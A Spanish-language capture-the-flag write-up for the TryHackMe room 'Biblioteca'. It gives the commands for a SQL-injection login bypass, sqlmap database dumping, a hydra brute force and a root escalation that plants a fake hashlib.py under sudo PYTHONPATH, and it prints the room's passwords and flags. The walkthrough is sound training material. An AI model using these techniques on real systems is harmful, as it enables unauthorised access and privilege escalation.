---
title: Biblioteca
parent: Rooms
nav_order: 2
---

# Biblioteca (room) — SQLi → password débil → Python Library Hijacking

Room de TryHackMe (Linux). La pista de la room es *"Hit 'em with the classics"*: todo el camino son vulnerabilidades **clásicas**. Dos flags: user (`/home/hazel/user.txt`) y root (`/root/root.txt`).

## La idea en humano (el camino completo)
1. **Entrar al sistema (foothold):** la web tiene un login vulnerable a **SQL injection**. Automatizamos con `sqlmap`, que además dumpea la base de datos y nos da el usuario `smokey` con su password. Con eso entramos por **SSH**.
2. **smokey → hazel:** la password de `hazel` es **literalmente `hazel`** (password = nombre de usuario). La clásica de las clásicas. `su hazel`.
3. **hazel → root:** `hazel` puede correr un script por `sudo` como root, y ese `sudo` permite pasar variables de entorno (`SETENV`). El script hace `import hashlib`. Le metemos un `hashlib.py` falso y apuntamos `PYTHONPATH` ahí → Python carga **nuestro** código como root. Esto se llama **Python Library Hijacking**.

> Los nombres de las flags cuentan la historia: `THM{G0Od_OLd_SQL_1nj3ct10n_&_w3@k_p@sSw0rd$}` y `THM{PytH0n_LiBr@RY_H1j@acKIn6}`.

## 1. Reconocimiento (nmap)
```
nmap -sV -sC <IP>
```
- Puertos típicos: **22 (SSH)** y **8000 (web, app Flask)**.

## 2. Foothold por SQL injection
La web (puerto 8000) tiene login vulnerable. La consulta es `... WHERE username = '%s' AND password = '%s'` (sin sanitizar).
- **Bypass manual** (para entender): usuario `' OR '1'='1' -- -`.
- **Automatizado con sqlmap** (dumpea la DB entera):
```
sqlmap -r login.req --batch --dump          # login.req = la request POST guardada (Burp / navegador)
# o directo:
sqlmap -u "http://<IP>:8000/login" --data="username=a&password=a" --batch --dump
```
- `sqlmap` detecta la inyección, extrae las tablas y saca las credenciales → `smokey : My_P@ssW0rd123`.

## 3. Acceso por SSH
```
ssh smokey@<IP>
# password: My_P@ssW0rd123
```

## 4. smokey → hazel (password débil, "the classic")
```
su hazel
# password: hazel      <- password = nombre de usuario
cat /home/hazel/user.txt     # USER FLAG
```
> Si no se te hubiera ocurrido probar `hazel:hazel`, el camino "oficial" es un brute force con hydra (`hydra -l hazel -P rockyou.txt ssh://<IP>`). La password era tan débil que cae con cualquier wordlist clásica.

## 5. hazel → root (Python Library Hijacking)
Primero, ver qué puede correr hazel por sudo:
```
sudo -l
# (root) SETENV: NOPASSWD: /usr/bin/python3 /home/hazel/hasher.py
```
Claves de por qué es explotable:
- `hasher.py` hace `import hashlib` (una librería).
- `SETENV` → podemos pasarle **variables de entorno** al sudo (normalmente las resetea).
- `PYTHONPATH` le dice a Python **dónde buscar módulos primero**.

El ataque: creamos un `hashlib.py` falso en un directorio escribible, y lo ponemos primero en el path:
```
echo 'import os; os.system("/bin/bash")' > /tmp/hashlib.py
sudo PYTHONPATH=/tmp /usr/bin/python3 /home/hazel/hasher.py
# al hacer 'import hashlib', Python carga /tmp/hashlib.py -> os.system("/bin/bash") como root
id                 # uid=0(root)
cat /root/root.txt # ROOT FLAG
```
- La shell de root salta **antes** de que el script pida "Enter a password to hash". (Si en vez de una shell hacés `os.system("cat /root/root.txt")`, después tira un error porque el hashlib falso no tiene `md5` — no importa, ya corriste tu código.)

## Lección clave (lo que me costó)
El `hasher.py` es `root:hazel` y su **access time era de 2021** → me hizo pensar "nunca se ejecuta, no es vector". **Error de razonamiento:** ese archivo no era un cron, era el objetivo del **sudo de hazel** (paso hazel→root). Moraleja: cuando un script tiene dueño/permisos raros, revisá el `sudo -l` del **dueño**, no solo cron/timers. Y siempre probá la clásica `password = usuario` antes de armar teorías complicadas.
